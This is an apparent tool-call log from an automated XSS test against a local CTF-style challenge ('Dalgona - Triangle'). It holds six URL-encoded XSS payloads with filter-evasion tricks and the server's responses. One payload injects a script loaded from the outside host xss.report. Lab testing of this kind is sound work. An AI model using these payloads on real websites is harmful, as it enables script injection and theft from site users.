# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-1
- **Identifier**: investigate_foreignobject_500_
- **Call ID**: 3ETGwMLmWyHtj4qXuUgHJCeBvW3

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32825
concurrent: 6
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 8192
method: GET
paths: |-
    /page?name=%22%3E%3Csvg%3E%3CforeignObject%3E%3Cdiv%20xmlns=%22http://www.w3.org/1999/xhtml%22%3E%3Cscript%3Ealert('XSS')%3C/script%3E%3C/div%3E%3C/foreignObject%3E%3C/svg%3E
    /page?name=%22%3E%3Csvg%3E%3CforeignObject%3E%3Cp%20xmlns=%22http://www.w3.org/1999/xhtml%22%20onload=alert('XSS')%3Etest%3C/p%3E%3C/foreignObject%3E%3C/svg%3E
    /page?name=%22%3E%3Csvg/onload=with(document)body.appendChild(createElement('script')).src='//xss.report/c'%3E
    /page?name=%22%3E%3Csvg/onload=window['al'+'ert']('XSS')%3E
    /page?name=%22%3E%3Csvg/onload=self['al'+'ert']('XSS')%3E
    /page?name=%22%3E%3Csvg/onload=top['al'+'ert']('XSS')%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/6] /page?name=%22%3E%3Csvg%3E%3CforeignObject%3E%3Cdiv%20xmlns=%22http://www.w3.org/1999/xhtml%22%3E%3Cscript%3Ealert('XSS')%3C/script%3E%3C/div%3E%3C/foreignObject%3E%3C/svg%3E -> Status: 200, Size: 1100 bytes
[info] [2/6] /page?name=%22%3E%3Csvg%3E%3CforeignObject%3E%3Cp%20xmlns=%22http://www.w3.org/1999/xhtml%22%20onload=alert('XSS')%3Etest%3C/p%3E%3C/foreignObject%3E%3C/svg%3E -> Status: 200, Size: 1095 bytes
[info] [4/6] /page?name=%22%3E%3Csvg/onload=window['al'+'ert']('XSS')%3E -> Status: 200, Size: 1033 bytes
[info] [6/6] /page?name=%22%3E%3Csvg/onload=top['al'+'ert']('XSS')%3E -> Status: 200, Size: 1030 bytes
[info] [3/6] /page?name=%22%3E%3Csvg/onload=with(document)body.appendChild(createElement('script')).src='//xss.report/c'%3E -> Status: 200, Size: 1089 bytes
[info] [5/6] /page?name=%22%3E%3Csvg/onload=self['al'+'ert']('XSS')%3E -> Status: 200, Size: 931 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Request #1: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Request #4: Found keyword 'XSS' in response
[info] Request #6: Found keyword 'XSS' in response
[info] Request #3: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2343469375.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=%22%3E%3Csvg%3E%3CforeignObject%3E%3Cdiv%20xmlns=%22http://www.w3.org/1999/xhtml%22%3E%3Cscript%3Ealert('XSS')%3C/script%3E%3C/div%3E%3C/foreignObject%3E%3C/svg%3E
Status: 200
Size: 1100 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:43:06 GMT
Content-Length: 1100


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg>oreignObject>iv xmlns="http://www.w3.org/1999/xhtml">cript>alert()script>div>foreignObject>svg>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg>oreignObject>iv xmlns="http://www.w3.org/1999/xhtml">cript>alert()script>div>foreignObject>svg>">
  24 |                 </form>
  25 |             </div>


--- Request #2 ---
Path: /page?name=%22%3E%3Csvg%3E%3CforeignObject%3E%3Cp%20xmlns=%22http://www.w3.org/1999/xhtml%22%20onload=alert('XSS')%3Etest%3C/p%3E%3C/foreignObject%3E%3C/svg%3E
Status: 200
Size: 1095 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:43:06 GMT
Content-Length: 1095


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg>oreignObject> xmlns="http://www.w3.org/1999/xhtml" onload=alert()>testp>foreignObject>svg>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg>oreignObject> xmlns="http://www.w3.org/1999/xhtml" onload=alert()>testp>foreignObject>svg>">
  24 |                 </form>
  25 |             </div>


--- Request #4 ---
Path: /page?name=%22%3E%3Csvg/onload=window['al'+'ert']('XSS')%3E
Status: 200
Size: 1033 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:43:06 GMT
Content-Length: 1033


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window['al' 'ert']()>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window['al' 'ert']()>">
  24 |                 </form>
  25 |             </div>


--- Request #6 ---
Path: /page?name=%22%3E%3Csvg/onload=top['al'+'ert']('XSS')%3E
Status: 200
Size: 1030 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:43:06 GMT
Content-Length: 1030


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=top['al' 'ert']()>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=top['al' 'ert']()>">
  24 |                 </form>
  25 |             </div>


--- Request #3 ---
Path: /page?name=%22%3E%3Csvg/onload=with(document)body.appendChild(createElement('script')).src='//xss.report/c'%3E
Status: 200
Size: 1089 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:43:08 GMT
Content-Length: 1089


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=with(document)body.appendChild(createElement('script')).src='//xss.report/c'>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=with(document)body.appendChild(createElement('script')).src='//xss.report/c'>">
  24 |                 </form>
  25 |             </div>


--- Request #5 ---
Path: /page?name=%22%3E%3Csvg/onload=self['al'+'ert']('XSS')%3E
Status: 200
Size: 931 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:43:09 GMT
Content-Length: 931


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=self['al' 'ert']()>">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=%22%3E%3Csvg%3E%3CforeignObject%3E...   200      1100      
[info] 2      /page?name=%22%3E%3Csvg%3E%3CforeignObject%3E...   200      1095      
[info] 4      /page?name=%22%3E%3Csvg/onload=window['al'+'e...   200      1033      
[info] 6      /page?name=%22%3E%3Csvg/onload=top['al'+'ert'...   200      1030      
[info] 3      /page?name=%22%3E%3Csvg/onload=with(document)...   200      1089      
[info] 5      /page?name=%22%3E%3Csvg/onload=self['al'+'ert...   200      931       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
